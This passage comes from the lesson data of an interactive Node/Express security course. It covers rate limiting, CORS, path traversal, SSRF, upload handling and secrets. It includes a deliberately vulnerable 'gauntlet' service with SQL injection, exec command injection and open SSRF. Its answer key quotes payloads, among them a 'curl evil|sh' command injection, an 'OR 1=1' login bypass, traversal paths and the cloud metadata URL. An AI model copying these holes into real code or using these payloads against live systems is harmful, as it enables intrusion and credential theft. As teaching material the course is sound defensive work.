        { type: "stepper", title: "Login brute force vs the rate limiter", note: "AUTH_RATE_LIMIT=3, window 15 minutes, one attacker IP.",
          steps: [
            { label: "Attempt 1", html: "No entry for this IP: create <code>{ count: 1, resetAt: now + 900 s }</code>. Wrong password → 401. <code>RateLimit-Remaining: 2</code>.", lanes: { map: ["203.0.113.9 → 1"], response: ["401"] } },
            { label: "Attempts 2–3", html: "Same window: count 2, then 3. Each still reaches scrypt (slow on purpose, ~100 ms), still 401.", lanes: { map: ["203.0.113.9 → 3"], response: ["401", "401"] } },
            { label: "Attempt 4", html: "count 4 > max 3: throw <code>AppError(429)</code> with <code>Retry-After: 898</code>. The router and scrypt never run, so the attack also stops costing CPU.", lanes: { map: ["203.0.113.9 → 4"], response: ["429 Retry-After"] } },
            { label: "Window ends", html: "After 15 minutes <code>resetAt &lt;= now</code>: the counter restarts. 3 guesses per 15 min ≈ 288 per day instead of millions.", lanes: { map: ["203.0.113.9 → 1 (new window)"], response: ["401"] } },
            { label: "What it doesn't stop", html: "A botnet with 10,000 IPs, or attempts spread across many accounts. Add a per-account counter (failed logins per email), alerts, and later MFA. And with 3 app instances, each has its own Map → use Redis.", lanes: { map: ["per IP only"], response: ["add per-account + shared store"] } },
          ] },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "\"CORS protects my API\": it only limits what browser pages on other origins can read.",
          "<code>cors({ origin: true, credentials: true })</code>: reflects every origin with cookies, the worst combination.",
          "Rate limiting by IP behind a proxy without <code>trust proxy</code>: everyone shares one IP, or <code>X-Forwarded-For</code> is spoofable if you trust it blindly.",
          "In-memory rate limit with several instances: the real limit becomes max × instances.",
          "Removing the body limit \"because uploads failed\": raise it only on the upload route, stream big files.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "What does Helmet do, and is it enough?",
          short: `<p>Helmet is Express middleware that sets security response headers: CSP, HSTS, nosniff, frame protection, referrer policy, cross-origin policies, and it removes <code>X-Powered-By</code>. Those make browsers safer when they handle our responses: less XSS impact, no clickjacking, no MIME sniffing, HTTPS only. It's not enough: headers do nothing for non-browser clients and nothing about authorization, injection, limits or secrets. For a pure JSON API the important ones are few, which is why TaskFlow sets them by hand.</p>`,
          wrong: `<p>"Helmet secures Express." It only configures browser features.</p>` },
        { type: "interviewer", level: "Senior", priority: "Should know", q: "Design rate limiting for TaskFlow running on 4 instances behind a load balancer.",
          short: `<p>Shared counters in Redis so all instances see the same numbers, with an atomic increment-and-expire per key. Keys by purpose: per IP and per account for login, per user or API key for the API, stricter for expensive routes. Set <code>trust proxy</code> to the exact number of proxies so <code>req.ip</code> is the real client and can't be spoofed. Return 429 with <code>Retry-After</code>. Choose fail-open or fail-closed if Redis is down (usually fail-open for the API, closed for login). And put a coarse limit at the edge too, the gateway or WAF, so floods never reach Node.</p>` },
        { type: "exercise", kind: "guided", title: "Per-account login limit", html: `<p>Extend login so an email gets at most 5 <b>failed</b> attempts per 15 minutes regardless of IP. Where does the counter go, and what does the client see?</p>`,
          solution: `<p>In the auth router (it needs the email and the result), not the generic middleware. Keep <code>failures: Map&lt;email, {count, resetAt}&gt;</code>; before verifying, if count ≥ 5 → 429 with <code>Retry-After</code>; on failure increment; on success delete. Use the same 429 for known and unknown emails so it doesn't reveal which accounts exist. In production: Redis, and alert on spikes.</p>` },
        { type: "exercise", kind: "independent", title: "Prove the CORS rule", html: `<p>Add a line to <code>security-smoke.mjs</code> that sends a preflight from <code>https://evil.example</code>. What status and headers come back, and why does the browser then refuse to send the real request?</p>`,
          solution: `<p>The middleware doesn't recognise the origin, so it calls <code>next()</code>. The request then reaches <code>requireAuth</code> on <code>/v1/tasks</code> (preflights carry no <code>Authorization</code> header) → <b>401</b> Problem Details, with no <code>Access-Control-Allow-Origin</code>. That's also why the allowlisted preflight must be answered <i>before</i> <code>requireAuth</code>, as TaskFlow does. The browser sees a failed preflight and never sends the DELETE. (A server-side tool doesn't do preflights at all; that's why auth still matters.)</p>` },
        { type: "quiz", questions: [
          { q: "Which header stops a browser from treating your JSON as HTML?", options: ["X-Content-Type-Options: nosniff", "Vary: Origin", "Retry-After", "X-Powered-By"], answer: 0, explain: "nosniff makes the browser honour the declared Content-Type." },
          { q: "Why send <code>Vary: Origin</code> with a dynamic Allow-Origin?", options: ["Required by Express", "So caches don't reuse one origin's CORS answer for another", "It speeds up preflight", "To block curl"], answer: 1, explain: "Without it a CDN could serve evil.example a response cached for the real app, or the reverse." },
          { q: "What status code for a rate-limited request?", options: ["403", "429 with Retry-After", "503", "401"], answer: 1, explain: "429 Too Many Requests (RFC 6585); Retry-After tells clients when to retry." },
          { q: "TaskFlow runs 3 instances, each with the in-memory limiter at 10. Real login limit per IP?", options: ["10", "Up to 30", "3", "Unlimited"], answer: 1, explain: "Each process counts separately. Use a shared store." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Security headers switch on browser protections; for an API: CSP none, nosniff, HSTS, no X-Powered-By.",
          "CORS is a browser read-permission, not authentication or CSRF protection.",
          "Allowlist origins, send Vary: Origin, never reflect-all with credentials.",
          "Limit everything: body size, string length, page size, request rate.",
          "In-memory rate limits are per process; use a shared store and correct trust proxy in production.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Write security-header and CORS middleware without a library and explain each line.",
          "Rate-limit login and explain the multi-instance and proxy pitfalls.",
          "Correct someone who says CORS protects an API.",
        ] },
        { type: "refs", links: [
          { title: "MDN: Cross-Origin Resource Sharing (CORS)", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" },
          { title: "MDN: Content-Security-Policy", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy" },
          { title: "OWASP Cheat Sheet: HTTP Security Response Headers", url: "https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" },
          { title: "Express: behind proxies (trust proxy)", url: "https://expressjs.com/en/guide/behind-proxies.html" },
          { title: "Express: express.json() options (limit)", url: "https://expressjs.com/en/api.html#express.json" },
          { title: "MDN: 429 Too Many Requests", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Status/429" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 4
    {
      id: "uploads-traversal-ssrf",
      title: "File uploads, path traversal and SSRF",
      priority: "Should know",
      crash: false,
      minutes: 16,
      blocks: [
        { type: "predict", question: "Attachments are saved under <code>uploads/</code>. A user downloads <code>GET /files?name=../.env</code>. What does this code serve?",
          code: `import path from "node:path";
const UPLOADS = path.resolve("uploads");
app.get("/files", (req, res) => {
  res.sendFile(path.join(UPLOADS, req.query.name));
});`,
          options: ["404: the file isn't in uploads/", "The server's .env file", "An error: path.join rejects ..", "Express 5 blocks it automatically"], answer: 1,
          explain: `<code>path.join</code> happily normalises <code>uploads/../.env</code> to <code>.env</code> one level up. That's <b>path traversal</b>: the attacker walks out of the intended folder. (Express's <code>res.sendFile</code> has a <code>root</code> option that rejects this; with an absolute path and no <code>root</code> it serves whatever you hand it.)` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Every app with attachments, avatars, exports or webhooks eventually ships one of these bugs. Interviewers like them because the fix needs understanding (resolve, then check the prefix; resolve DNS, then check the IP), not a package.</p>` },
        { type: "text", html: `<p><b>Path traversal</b>: user input becomes part of a file path and uses <code>..</code>, absolute paths or encoded separators to escape a base folder. Fix: <code>path.resolve(base, input)</code>, then confirm the result still starts with <code>base + path.sep</code>. Better: don't use user names on disk at all; store uploads under a random id (<code>crypto.randomUUID()</code>) and keep the original name in the database.</p>
          <p><b>Upload rules</b>:</p>
          <ul><li>Limit size per file and per request; stream to disk or object storage (S3 etc.) instead of buffering in memory.</li>
          <li>Decide the type from the content (magic bytes) and an allowlist, not from the client's <code>Content-Type</code> or extension.</li>
          <li>Store outside the web root, under generated names; serve with <code>Content-Disposition: attachment</code> and <code>nosniff</code> so an uploaded "image" containing HTML never renders on your origin.</li>
          <li>Scan for malware if users share files; strip image metadata (EXIF location) if privacy matters.</li></ul>
          <p><b>SSRF</b> (server-side request forgery, API7): the server fetches a URL the attacker chose. TaskFlow's new "webhook URL" setting will POST to whatever URL a user saves. Saved as <code>http://169.254.169.254/latest/meta-data/</code>, it asks the cloud <b>metadata service</b>, which on some setups hands out the server's cloud credentials. Or it pokes <code>http://localhost:6379</code> (Redis) or internal admin panels that trust "anything from inside".</p>
          <p>Fix: allow only <code>https:</code>, resolve the hostname, and reject loopback, private, link-local and other internal ranges. Pin the resolved IP for the actual request, because DNS can return a public IP to your check and an internal one to your fetch a second later (<b>DNS rebinding</b>). Don't follow redirects blindly (re-check each hop), set short timeouts and size limits, and ideally send webhooks from an egress proxy or network zone that can't reach internal hosts at all.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>In the browser, the same-origin policy stops a page from reading your company intranet. A server has no such fence: it sits <i>inside</i> the network, so an SSRF turns your API into a browser that attackers drive from the inside. <b>Where it breaks:</b> there's no built-in policy to lean on; you write the allowlist.</p>` },
        { type: "code", lang: "node", label: "traversal.mjs", code: `import path from "node:path";
const UPLOADS = path.resolve("uploads");

function unsafePath(name) { return path.join(UPLOADS, name); }
function safePath(name) {
  const full = path.resolve(UPLOADS, name);
  if (!full.startsWith(UPLOADS + path.sep)) throw new Error(\`blocked: \${name}\`);
  return full;
}
for (const name of ["report.pdf", "../.env", "..\\\\..\\\\secrets.txt", "/etc/passwd"]) {
  console.log(JSON.stringify(name), "unsafe →", path.relative(UPLOADS, unsafePath(name)) || ".");
  try { console.log("   safe →", path.relative(UPLOADS, safePath(name))); }
  catch (e) { console.log("   safe →", e.message); }
}`,
          output: `"report.pdf" unsafe → report.pdf
   safe → report.pdf
"../.env" unsafe → ..\\.env
   safe → blocked: ../.env
"..\\\\..\\\\secrets.txt" unsafe → ..\\..\\secrets.txt
   safe → blocked: ..\\..\\secrets.txt
"/etc/passwd" unsafe → etc\\passwd
   safe → blocked: /etc/passwd`,
          note: "Run on Windows, so separators print as \\ and backslashes count as separators. On Linux, '..\\\\..\\\\secrets.txt' is a (weird) plain file name and stays inside. Either way the resolve-then-prefix check is the portable rule. The + path.sep matters: without it, a sibling folder like uploads-old/ would pass a plain startsWith(UPLOADS)." },
        { type: "code", lang: "node", label: "ssrf.mjs", code: `import { BlockList, isIP } from "node:net";
import { lookup } from "node:dns/promises";

const blocked = new BlockList();
blocked.addSubnet("127.0.0.0", 8);     // loopback
blocked.addSubnet("10.0.0.0", 8);      // private
blocked.addSubnet("172.16.0.0", 12);   // private
blocked.addSubnet("192.168.0.0", 16);  // private
blocked.addSubnet("169.254.0.0", 16);  // link-local: cloud metadata 169.254.169.254
blocked.addAddress("::1", "ipv6");

async function checkWebhookUrl(raw) {
  const url = new URL(raw);
  if (url.protocol !== "https:") return "rejected: https only";
  const { address, family } = await lookup(url.hostname);
  if (blocked.check(address, family === 6 ? "ipv6" : "ipv4")) return \`rejected: \${url.hostname} → \${address} is internal\`;
  return \`allowed: \${url.hostname} → \${isIP(address) ? "public IP" : address}\`;
}
for (const u of ["http://example.com/hook", "https://169.254.169.254/latest/meta-data/", "https://localhost:3000/admin", "https://10.1.2.3/"]) {
  console.log(u, "→", await checkWebhookUrl(u));
}`,
          output: `http://example.com/hook → rejected: https only
https://169.254.169.254/latest/meta-data/ → rejected: 169.254.169.254 → 169.254.169.254 is internal
https://localhost:3000/admin → rejected: localhost → ::1 is internal
https://10.1.2.3/ → rejected: 10.1.2.3 → 10.1.2.3 is internal`,
          note: "net.BlockList is built into Node. This is a teaching subset: a production list also needs 0.0.0.0/8, 100.64.0.0/10, IPv6 private/link-local (fc00::/7, fe80::/10), IPv4-mapped IPv6, and must check every address lookup returns (all: true), then connect to the checked IP." },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "<code>path.join(base, input)</code> without a prefix check after resolving.",
          "<code>startsWith(base)</code> without <code>+ path.sep</code> (sibling-folder bypass).",
          "Trusting the uploaded file's <code>Content-Type</code> or extension.",
          "Serving uploads inline from the main origin (stored XSS via an \"image\").",
          "SSRF filter on the hostname string only (<code>localhost</code>, <code>127.0.0.1</code>) instead of the resolved IP: <code>0x7f000001</code>, IPv6 and DNS names bypass it.",
          "Following redirects after validating only the first URL.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Should know", q: "How do you handle file uploads securely in Express?",
          short: `<p>Limit size per file and request, and stream instead of buffering. Check type by magic bytes against an allowlist. Store outside the web root, ideally in object storage, under a random id; the original name only goes in the database. Serve downloads through an authorized route that checks ownership, with <code>Content-Disposition: attachment</code> and <code>nosniff</code>, or from a separate domain. Scan if files are shared. And never build paths from user input without resolve plus a prefix check.</p>` },
        { type: "interviewer", level: "Senior", priority: "Should know", q: "Users can register a webhook URL. What could go wrong and how do you design it?",
          short: `<p>SSRF: the server becomes a proxy into our network, the cloud metadata endpoint or internal services. I'd require https, resolve DNS and block private, loopback, link-local and metadata ranges for every resolved address, then connect to that checked IP to defeat DNS rebinding; re-validate on redirects or disable them; short timeouts and response size caps; send from workers in an egress-restricted network or through a proxy; sign payloads with HMAC so receivers can verify us; and rate-limit plus retry with backoff. On AWS, require IMDSv2 so a plain GET can't read metadata.</p>`,
          wrong: `<p>"Validate the URL with a regex that blocks 'localhost'."</p>` },
        { type: "bughunt", html: `<p>The avatar endpoint below has three security problems. Find them.</p>`,
          code: `app.post("/v1/me/avatar", requireAuth(config), express.raw({ type: "*/*", limit: "50mb" }), async (req, res) => {
  const name = req.get("x-file-name");                  // e.g. "me.png"
  if (!req.get("content-type").startsWith("image/")) throw new ValidationError([{ field: "file", message: "image only" }]);
  await writeFile(path.join("public/avatars", name), req.body);
  res.status(201).json({ url: "/avatars/" + name });
});`,
          hint: "Look at the name, the type check, the size and where the file is served from.",
          answer: `<p><b>1. Path traversal / overwrite</b>: <code>x-file-name: ../../src/app.js</code> writes outside the folder, and two users with <code>me.png</code> overwrite each other. Use <code>randomUUID() + ".png"</code>.<br><b>2. Type trusted from the client</b>: <code>Content-Type: image/png</code> with an HTML body passes; served from <code>public/</code> on our origin it's stored XSS. Check magic bytes, re-encode images, serve with <code>nosniff</code>, ideally from another domain.<br><b>3. 50 MB buffered in memory per request</b> (API4): a few parallel uploads exhaust RAM. Use a small limit (avatars: ~2 MB) and stream to storage.</p>` },
        { type: "exercise", kind: "guided", title: "Secure download route", html: `<p>Write <code>GET /v1/tasks/:id/attachments/:fileId</code>. It must check the user owns the task, find the stored file by id (no user path), and send it as a download.</p>`,
          solution: `<pre><code>router.get("/:id/attachments/:fileId", async (req, res) =&gt; {
  const file = await service.getAttachment(req.user, Number(req.params.id), req.params.fileId); // 404 if not owner
  res.set("X-Content-Type-Options", "nosniff");
  res.download(file.storedName, file.originalName, { root: UPLOADS }); // root rejects ../ in storedName
});</code></pre><p>Authorization in the service, the stored name is a server-generated UUID, and <code>root</code> is a second guard.</p>` },
        { type: "exercise", kind: "independent", title: "Harden the SSRF check", html: `<p>Extend <code>checkWebhookUrl</code> to (a) check <b>all</b> addresses (<code>lookup(host, { all: true })</code>), (b) block <code>fc00::/7</code> and <code>fe80::/10</code>, and (c) return the checked IP so the caller connects to it.</p>`,
          solution: `<pre><code>blocked.addSubnet("fc00::", 7, "ipv6");
blocked.addSubnet("fe80::", 10, "ipv6");
const addrs = await lookup(url.hostname, { all: true });
for (const a of addrs) if (blocked.check(a.address, a.family === 6 ? "ipv6" : "ipv4")) throw new Error("internal address");
return { url, ip: addrs[0].address }; // connect to ip, send Host / SNI = url.hostname</code></pre><p>Connecting to the checked IP (e.g. a custom <code>lookup</code> in an <code>http.Agent</code>) is what defeats DNS rebinding.</p>` },
        { type: "quiz", questions: [
          { q: "Safest way to name uploaded files on disk?", options: ["The client's file name", "Sanitised client name", "Server-generated random id", "Timestamp + client name"], answer: 2, explain: "Nothing user-controlled reaches the path; the original name lives in the DB." },
          { q: "Why <code>startsWith(UPLOADS + path.sep)</code> and not <code>startsWith(UPLOADS)</code>?", options: ["Speed", "Otherwise <code>uploads-old/x</code> passes", "Windows only", "No reason"], answer: 1, explain: "A sibling folder sharing the prefix would pass the plain check." },
          { q: "Why must an SSRF check look at the resolved IP?", options: ["DNS names and encodings can point anywhere internal", "Faster", "Node requires it", "To support http"], answer: 0, explain: "<code>evil.example</code> can resolve to 10.0.0.5; <code>0x7f000001</code> is 127.0.0.1." },
          { q: "What is DNS rebinding in this context?", options: ["DNS cache poisoning of clients", "DNS answers public for the check, internal for the fetch", "Using DoH", "Changing the TTL to 0 for speed"], answer: 1, explain: "Fix: connect to the exact IP you validated." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Resolve, then prefix-check with path.sep; better, never put user names in paths.",
          "Uploads: size limits, streaming, magic-byte type checks, random names, served as attachments.",
          "SSRF turns your server into an inside-the-network proxy; cloud metadata is the prize.",
          "Validate the resolved IP, connect to that IP, re-check redirects, use timeouts.",
          "Network controls (egress proxy, IMDSv2) back up code checks.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Write a traversal-safe path helper and explain the sep detail.",
          "List the rules for a secure upload and download flow.",
          "Design an SSRF-safe webhook sender.",
        ] },
        { type: "refs", links: [
          { title: "OWASP: Path Traversal", url: "https://owasp.org/www-community/attacks/Path_Traversal" },
          { title: "OWASP Cheat Sheet: File Upload", url: "https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" },
          { title: "OWASP Cheat Sheet: SSRF Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" },
          { title: "OWASP API7:2023 Server Side Request Forgery", url: "https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/" },
          { title: "Node.js: net.BlockList", url: "https://nodejs.org/api/net.html#class-netblocklist" },
          { title: "Express: res.sendFile (root option)", url: "https://expressjs.com/en/api.html#res.sendFile" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 5
    {
      id: "secrets-review-gauntlet",
      title: "Secrets, least privilege, dependencies and the insecure-API gauntlet",
      priority: "Must know",
      crash: false,
      minutes: 20,
      blocks: [
        { type: "predict", question: "A developer committed <code>.env</code> with the production DB password, noticed after 5 minutes, and pushed a commit deleting it. Is that enough?",
          code: `git rm .env
git commit -m "remove secrets"
git push`,
          options: ["Yes, the file is gone", "No: it's still in git history and may already be copied; rotate the password", "Yes, if the repo is private", "Only if they also run npm audit"], answer: 1,
          explain: `The secret is in history, in every clone and fork, in CI caches, and bots scan public pushes within minutes. Treat it as leaked: <b>rotate</b> it first, then clean history if you want, then add scanning so it doesn't happen again.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Senior interviews often end with "here's some code, what's wrong with it?". Reviewing quickly and ranking by impact is a skill. This lesson gives you the checklist and then makes you use it on the intern's <code>legacy-reports</code> service.</p>` },
        { type: "text", html: `<p><b>Secrets</b> (DB passwords, API keys, signing keys) come from the environment or a secret manager (AWS Secrets Manager, Vault, Kubernetes secrets), never the repo (ch04). Validate them at startup (TaskFlow's <code>loadConfig</code> refuses a short <code>JWT_SECRET</code> in production), never log them, and plan rotation: how do we change this key without downtime?</p>
          <p><b>Least privilege</b>: every identity gets only what it needs. The app's DB user can <code>SELECT/INSERT/UPDATE/DELETE</code> on its tables, not <code>DROP</code> or create users; migrations run with a separate user. The container runs as a non-root user. A cloud role for the webhook worker can't read the S3 bucket of invoices. When something is breached, least privilege decides how bad the day is.</p>
          <p><b>Dependencies</b> are code you didn't review: <code>npm ci</code> from a lockfile, <code>npm audit</code> in CI, fewer packages, watch for typosquats, and be careful with <code>postinstall</code> scripts (ch04). Keep Node itself on a supported LTS: security releases only land there.</p>
          <p><b>Errors and logs</b>: no stack traces or SQL in responses (TaskFlow's error handler hides 5xx details), but log enough to investigate: failed logins, 403/404 spikes, rate-limit hits, with the request id, never the password or token.</p>
          <p><b>The Node permission model</b>: Node 22 can restrict what a process may touch with <code>--permission</code> (stable since Node 23.5/22.13 as <code>--permission</code>, with <code>--allow-fs-read</code>, <code>--allow-fs-write</code>, <code>--allow-child-process</code>…). It's a seatbelt against a malicious dependency, not a sandbox for untrusted code; the docs say so explicitly.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>Everything in a frontend bundle is public, so you already know "no secrets in the client". The backend version is subtler: secrets <i>are</i> on the server, so the questions become who else can read them (repo, logs, CI, error responses) and how much one leaked key unlocks. <b>Where it breaks:</b> a server secret leak is usually worse: it's the database, not a public API key with a referrer check.</p>` },
        { type: "list", style: "checklist", title: "Code review checklist (use it on the gauntlet)", items: [
          "AuthN on every non-public route? AuthZ (owner/role) on every object and function?",
          "Input validated with an allowlist (types, lengths, enums)? Mass assignment possible?",
          "Any string-built SQL, shell, regex, path or HTML?",
          "Limits: body size, page size, rate, timeouts?",
          "Secrets in code, logs or responses? Errors leaking internals?",
          "Crypto: password hashing, token verification, randomness (<code>crypto.randomUUID</code>, not <code>Math.random</code>)?",
          "Outbound requests: SSRF? Third-party data trusted blindly?",
          "Event loop: sync crypto/fs, unbounded loops, ReDoS?",
        ] },
        { type: "bughunt", html: `<p><b>The gauntlet.</b> This is the intern's <code>legacy-reports</code> service. Priya counted at least ten problems. Find as many as you can, then rank the top three by impact.</p>`,
          code: `import express from "express";
import { exec } from "node:child_process";
import crypto from "node:crypto";
import { db } from "./db.js";

const app = express();
app.use(express.json({ limit: "50mb" }));
app.use((req, res, next) => { res.set("Access-Control-Allow-Origin", req.get("origin")); res.set("Access-Control-Allow-Credentials", "true"); next(); });

const JWT_SECRET = "secret123";

app.post("/login", (req, res) => {
  const { email, password } = req.body;
  const hash = crypto.createHash("md5").update(password).digest("hex");
  const user = db.prepare(\`SELECT * FROM users WHERE email = '\${email}' AND password = '\${hash}'\`).get();
  if (!user) return res.status(401).json({ error: "wrong password for " + email });
  console.log("login", email, password);
  res.json({ token: sign({ id: user.id, role: user.role }, JWT_SECRET), user });
});

app.get("/reports/:id", auth, (req, res) => {
  res.json(db.prepare("SELECT * FROM reports WHERE id = ?").get(req.params.id));
});

app.post("/reports/:id/export", auth, (req, res) => {
  exec(\`zip /tmp/out.zip reports/\${req.body.file}\`, () => res.sendFile("/tmp/out.zip"));
});

app.get("/fetch", (req, res) => fetch(req.query.url).then((r) => r.text()).then((t) => res.send(t)));

app.use((err, req, res, next) => res.status(500).json({ error: err.message, stack: err.stack }));
app.listen(3000);`,
          hint: "Use the checklist above, top to bottom. There are problems in setup, login, every route and the error handler.",
          answer: `<ol>
          <li><b>SQL injection in login</b> (string-built query): <code>email = "' OR 1=1 --"</code> logs in as the first user. → <code>?</code> placeholders.</li>
          <li><b>MD5 password hashing</b>, unsalted, fast. → scrypt/Argon2id/bcrypt with salt (ch10).</li>
          <li><b>Hard-coded, weak JWT secret</b> <code>"secret123"</code> in the repo. → env/secret manager, ≥32 random bytes, validated at startup, rotate.</li>
          <li><b>Password logged</b> in plain text. → never log credentials or tokens.</li>
          <li><b>User enumeration + reflected data</b>: error says "wrong password for x" (confirms email exists); response returns the full <code>user</code> row incl. password hash (API3). → generic message, output DTO.</li>
          <li><b>BOLA on <code>/reports/:id</code></b>: any logged-in user reads any report (API1). → owner-scoped query, 404.</li>
          <li><b>Command injection in export</b>: <code>file = "x; curl evil|sh"</code> via <code>exec</code>. Also <b>path traversal</b> (<code>../../etc</code>) and a shared <code>/tmp/out.zip</code> race between users. → <code>execFile</code> with args, validated ids, per-request temp file, or a zip library streaming to the response.</li>
          <li><b>SSRF on <code>/fetch</code></b>, also <b>unauthenticated</b>, and it returns the body as HTML on our origin (reflected XSS). → remove it, or allowlist + IP checks + auth.</li>
          <li><b>CORS reflects any origin with credentials</b>: every website can read responses with the user's cookies. → allowlist.</li>
          <li><b>50 MB JSON limit</b> and no rate limit on login (API4, API2). → 100 kb, login limiter.</li>
          <li><b>Error handler leaks <code>err.message</code> and stack</b> for every error (API8). → Problem Details, hide 5xx details, log server-side with request id.</li>
          <li><b>No security headers</b>, <code>X-Powered-By</code> still on, no input validation on any body (<code>password</code> could be an object → <code>update()</code> throws).</li>
          </ol>
          <p><b>Top three by impact:</b> SQL injection in login (full auth bypass, unauthenticated), command injection in export (remote code execution), SSRF on an unauthenticated route (internal network and cloud credentials). BOLA is a close fourth: it's the one most likely to be exploited quietly by a normal user.</p>` },
        { type: "interviewer", level: "Senior", priority: "Must know", q: "A developer pushed an AWS key to a public GitHub repo an hour ago. What do you do, in order?",
          short: `<p>First contain: revoke or rotate the key immediately; deleting the commit doesn't help since it's already been scraped. Then assess: check CloudTrail and billing for activity with that key since the push, and look for new users, keys or instances the attacker might have created for persistence. Then clean up: purge it from history if needed, and check other places the key lived. Then prevent: secret scanning with push protection, pre-commit hooks, short-lived credentials (roles instead of long-lived keys), least-privilege policies so a leak unlocks less. And write a blameless post-mortem.</p>`,
          wrong: `<p>"Force-push to remove the commit." The key is already copied; rotation comes first.</p>` },
        { type: "exercise", kind: "guided", title: "Least-privilege DB users", html: `<p>Write the PostgreSQL statements to create <code>taskflow_app</code> (read/write task and user rows) and <code>taskflow_migrate</code> (can change schema). The app user must not be able to <code>DROP TABLE</code>.</p>`,
          solution: `<pre><code>CREATE ROLE taskflow_migrate LOGIN PASSWORD '…from secret manager…';
CREATE ROLE taskflow_app LOGIN PASSWORD '…from secret manager…';
GRANT USAGE ON SCHEMA public TO taskflow_app;
GRANT SELECT, INSERT, UPDATE, DELETE ON ALL TABLES IN SCHEMA public TO taskflow_app;
GRANT USAGE ON ALL SEQUENCES IN SCHEMA public TO taskflow_app;
ALTER DEFAULT PRIVILEGES FOR ROLE taskflow_migrate IN SCHEMA public
  GRANT SELECT, INSERT, UPDATE, DELETE ON TABLES TO taskflow_app;
-- tables are created and owned by taskflow_migrate; only owners can DROP/ALTER them</code></pre><p>The app connects as <code>taskflow_app</code>; the deploy pipeline runs migrations as <code>taskflow_migrate</code>.</p>` },
        { type: "exercise", kind: "independent", title: "Fix the gauntlet", html: `<p>Rewrite <code>legacy-reports</code>'s <code>/login</code> and <code>/reports/:id</code> using TaskFlow's patterns: <code>parseCredentials</code>, <code>verifyPassword</code>, <code>signToken</code> with config, owner-scoped query, Problem Details errors.</p>`,
          solution: `<pre><code>app.post("/login", rateLimit({ windowMs: 900_000, max: config.authRateLimit }), async (req, res) =&gt; {
  const { email, password } = parseCredentials(req.body);          // types + lengths, 422 otherwise
  const user = db.prepare("SELECT id, role, password_hash FROM users WHERE email = ?").get(email);
  const ok = await verifyPassword(password, user?.password_hash ?? DUMMY_HASH);
  if (!user || !ok) throw new UnauthorizedError("Invalid email or password");
  res.json({ accessToken: signToken({ sub: String(user.id), role: user.role }, { secret: config.jwtSecret, ttlSec: config.tokenTtlSec }) });
});
app.get("/reports/:id", requireAuth(config), (req, res) =&gt; {
  const r = db.prepare("SELECT id, title, created_at FROM reports WHERE id = ? AND owner_id = ?").get(Number(req.params.id), req.user.id);
  if (!r) throw new NotFoundError("Report");
  res.json(r);
});</code></pre>` },
        { type: "quiz", questions: [
          { q: "A secret was committed and pushed. First action?", options: ["Rewrite git history", "Rotate/revoke the secret", "Make the repo private", "Add it to .gitignore"], answer: 1, explain: "Assume it's copied. Rotation makes the leaked value useless." },
          { q: "Why separate DB users for migrations and the app?", options: ["Performance", "A compromised app can't drop or alter tables", "Postgres requires it", "To use two pools"], answer: 1, explain: "Least privilege limits blast radius." },
          { q: "What is Node's <code>--permission</code> flag?", options: ["A sandbox for untrusted code", "A seatbelt restricting fs/child process/worker access for your own app", "A replacement for auth", "An npm feature"], answer: 1, explain: "The docs are explicit that it doesn't protect against malicious code that is already running with full trust; it limits what the process can do by mistake or via a compromised dependency." },
          { q: "In the gauntlet, which bug lets an unauthenticated attacker log in as anyone?", options: ["CORS", "SQL injection in /login", "Error stack", "50mb limit"], answer: 1, explain: "<code>' OR 1=1 --</code> in the email." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Secrets from env/secret manager, validated at startup, never logged; a leaked secret is rotated first.",
          "Least privilege for DB users, containers, cloud roles: it decides the blast radius.",
          "Dependencies: lockfile, npm ci, npm audit, fewer packages, supported Node LTS.",
          "Errors: hide internals from clients, log details with request id server-side.",
          "Review with a checklist and rank by impact: unauthenticated RCE/injection first.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Find 10+ issues in an insecure Express service and rank them.",
          "Explain the incident response for a leaked key.",
          "Set up least-privilege DB roles for app and migrations.",
        ] },
        { type: "refs", links: [
          { title: "OWASP Cheat Sheet: Secrets Management", url: "https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" },
          { title: "Node.js: Permissions", url: "https://nodejs.org/api/permissions.html" },
          { title: "npm docs: npm audit", url: "https://docs.npmjs.com/cli/commands/npm-audit" },
          { title: "PostgreSQL: GRANT", url: "https://www.postgresql.org/docs/current/sql-grant.html" },
          { title: "OWASP Cheat Sheet: Node.js Security", url: "https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" },
        ] },
      ],
    },
  ],

  flashcards: [
    { q: "OWASP API Security Top 10 (2023): API1–API5?", a: "<p>API1 BOLA · API2 Broken Authentication · API3 Broken Object Property Level Authorization · API4 Unrestricted Resource Consumption · API5 Broken Function Level Authorization.</p>" },
    { q: "OWASP API 2023: API6–API10?", a: "<p>API6 Unrestricted Access to Sensitive Business Flows · API7 SSRF · API8 Security Misconfiguration · API9 Improper Inventory Management · API10 Unsafe Consumption of APIs.</p>" },
    { q: "The one rule behind every injection fix?", a: "<p>Keep code and data in separate channels: placeholders, argument arrays, typed DTOs, context encoding.</p>" },
